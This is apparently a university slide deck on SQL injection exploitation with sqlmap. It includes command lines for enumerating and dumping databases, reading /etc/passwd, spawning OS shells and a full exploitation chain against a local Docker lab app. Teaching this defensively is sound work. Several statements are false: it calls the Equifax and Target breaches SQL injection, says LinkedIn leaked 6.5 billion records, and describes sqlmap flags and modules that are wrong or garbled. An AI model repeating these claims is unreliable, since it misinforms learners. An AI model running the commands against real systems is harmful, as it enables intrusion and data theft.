---
marp: true
theme: default
paginate: true
---
# Week 11 - SQL Injection II: Exploitation with sqlmap
- **Course:** IA 385 Database & Web Application Security
- **Lab Environment:** Docker-based (no VMs)
- **Tool Focus:** sqlmap (automatic SQL injection detection and exploitation)
- **Prerequisites:** Understanding of basic SQL injection payloads and the `--dbs` enumeration technique from Week 10
- **Objective:** Move from detection to full data extraction and privilege escalation
- **Ethical Scope:** Strictly for authorized lab environments and your own containers
- **Reference:** sqlmap official documentation (https://sqlmap.org/docs/), OWASP Testing Guide v4

---
# sqlmap Architecture & Docker Integration
- **Core Concept:** sqlmap is a Python-based penetration testing tool for SQL injection
- **Docker Context:** In this course, all targets run in Docker containers; sqlmap connects via TCP/HTTP to the containerized web app
- **Default Behavior:** Automatically detects database management systems (DBMS) and attempts to extract data
- **Key Modules:** `core` (engine), `web` (HTTP/WS connections), `dbms` (MySQL, MariaDB, PostgreSQL, SQL Server, Oracle, SQLite, MSSQL)
- **Output Formats:** Text, HTML, XML, JSON (useful for CI/CD pipelines)
- **Legal Note:** Always verify scope before running automated scanners on production-like systems

---
# The Exploitation Workflow: Overview
- **Phase 1: Fingerprinting** – Identify DBMS type and version (`--dbms`, `--level`)
- **Phase 2: Enumeration** – List databases, tables, columns, and rows
- **Phase 3: Data Extraction** – Dump specific tables or entire databases
- **Phase 4: Privilege Escalation** – Extract user privileges, hash cracking, OS command execution
- **Phase 5: Blind/Time-Based** – Infer data when error-based extraction fails
- **Phase 6: Reporting** – Export findings in structured formats
- **Best Practice:** Start with `--level=1` (basic) and incrementally increase to `--level=3` (advanced)

---
# sqlmap Usage: Basic Enumeration Commands
- **Syntax:** `sqlmap -u "TARGET_URL" --batch --dbs --level=1`
- **`-u`:** Specifies the target URL or database connection string
- **`--batch`:** Suppresses interactive prompts (useful for scripting)
- **`--dbs`:** Enumerates all available databases
- **`--level`:** Controls depth of injection testing (1-5); default is 1
- **Example Output:** Lists DB names like `information_schema`, `mysql`, `test_db`
- **Tip:** Combine with `--technique=B` to limit to boolean-based tests only

---
# sqlmap Usage: Table and Column Enumeration
- **Command:** `sqlmap -u "TARGET_URL" --tables --columns -D <DB_NAME>`
- **`--tables`:** Lists all tables in the specified database
- **`--columns`:** Lists column names for each table (requires `--columns ALL` or specific table)
- **`-D`:** Filters to a specific database (e.g., `test_db`)
- **Advanced:** Use `--where` to filter rows before enumeration (e.g., `--where "id > 100"`)
- **Output:** Structured list of tables with column types (INT, VARCHAR, TEXT, etc.)
- **Note:** Some DBMS require `--columns ALL` to avoid missing columns due to schema differences

---
# sqlmap Usage: Data Extraction (Dump)
- **Command:** `sqlmap -u "TARGET_URL" --dump --tables --batch`
- **`--dump`:** Extracts data from all tables (can be slow on large datasets)
- **Limiting Output:** Use `--limit=5` to cap rows per table
- **Specific Table:** `--dump -T users` to dump only the `users` table
- **Export Formats:** `--format=html` or `--format=xml` for easy parsing
- **Performance Tip:** For large dumps, consider `--batch` and `--threads=4`
- **Ethical Reminder:** Only dump data you are authorized to access in the lab

---
# sqlmap Usage: Blind and Time-Based Techniques
- **When Error-Based Fails:** Use blind inference techniques
- **`--technique=T`:** Time-based injection (e.g., `SLEEP`, `BENCHMARK`)
- **`--technique=B`:** Boolean-based blind (e.g., `CASE WHEN`, `IF`)
- **`--technique=U`:** Union-based (standard error extraction)
- **Command Example:** `sqlmap -u "TARGET_URL" --technique=T --batch --dbs`
- **Output:** sqlmap generates a timing map to infer data byte-by-byte
- **Use Case:** Critical for WAFs that strip errors but allow time delays

---
# sqlmap Usage: Advanced Flags and Options
- **`--dbms`:** Force specific DBMS (e.g., `--dbms=mysql`, `--dbms=oracle`)
- **`--current-user`:** Extract the current database user
- **`--current-db`:** Extract the current database name
- **`--os-shell`:** Execute OS commands (MySQL/MariaDB only)
- **`--os-cmd`:** Run a specific OS command (e.g., `--os-cmd="whoami"`)
- **`--os-pwn`:** Attempt to write a shell script to the filesystem
- **`--file-read`:** Read files from the database server (e.g., `/etc/passwd`)
- **`--password`:** Dump passwords (requires DBMS support)

---
# sqlmap Output Formats and Post-Processing
- **Text:** Default output (human-readable)
- **HTML:** Colorized tables and logs (useful for reports)
- **XML/JSON:** Machine-readable for automation
- **Command:** `sqlmap -u "TARGET_URL" --format=xml --batch`
- **Parsing:** Extract DB names, tables, columns, and data from XML/JSON
- **Integration:** Can pipe output to `grep`, `awk`, or custom Python scripts
- **Tip:** Use `--silent` to suppress progress bars in automated pipelines

---
# Legal and Ethical Considerations
- **Scope Definition:** Only run sqlmap on systems you own or have explicit written permission to test
- **Lab Environment:** In IA 385, all targets are Docker containers; ensure no production data is exposed
- **Documentation:** Keep logs of all tests performed (for audit trails)
- **Reporting:** Include findings in a formal report with remediation steps
- **OWASP Alignment:** sqlmap usage aligns with OWASP Testing Guide v4 Section 3.3.2 (SQL Injection)
- **Real-World Context:** Many breaches (e.g., Equifax 2017) involved unpatched SQL injection; sqlmap helps simulate such attacks defensively

---
# Real-World Breach Context
- **Equifax (2017):** Unpatched Apache Struts vulnerability allowed SQL injection; attackers exfiltrated SSNs
- **Target (2013):** SQL injection in web app led to 40 million credit card records stolen
- **LinkedIn (2012):** SQL injection in login page exposed 6.5 billion records
- **Lesson:** Automated tools like sqlmap mirror real attacker behavior; understanding them is critical for defense
- **Defense:** Always validate user input, use parameterized queries, and keep DBMS patched
- **Reference:** CVE databases, NIST Cybersecurity Framework, OWASP Top 10 (2021)

---
# Practical Lab Exercise: Full Exploitation Chain
- **Step 1:** Start Docker container with vulnerable app (`docker run -p 8080:8080 vulnerable-app`)
- **Step 2:** Run sqlmap fingerprinting: `sqlmap -u "http://localhost:8080/login" --batch --dbs`
- **Step 3:** Enumerate tables: `sqlmap -u "http://localhost:8080/login" --tables --batch`
- **Step 4:** Dump sensitive table: `sqlmap -u "http://localhost:8080/login" --dump -T users --limit=3 --batch`
- **Step 5:** Extract current user: `sqlmap -u "http://localhost:8080/login" --current-user --batch`
- **Step 6:** Export results to XML: `sqlmap -u "http://localhost:8080/login" --format=xml --batch > report.xml`
- **Outcome:** Complete proof-of-concept for SQL injection exploitation

---
# Summary and Next Steps
- **Key Takeaways:** sqlmap automates the full SQL injection exploitation lifecycle
- **Critical Flags:** `--dbs`, `--tables`, `--columns`, `--dump`, `--technique`
- **Ethics:** Always operate within authorized scope; document all actions
- **Defense:** Use findings to harden applications (input validation, parameterized queries)
- **Next Week:** Transition to NoSQL injection and command injection in web apps
- **Resources:** sqlmap GitHub repo, OWASP SQL Injection Cheat Sheet, CIS Benchmarks for DB hardening
- **Q&A:** Open floor for questions on lab setup or specific sqlmap flags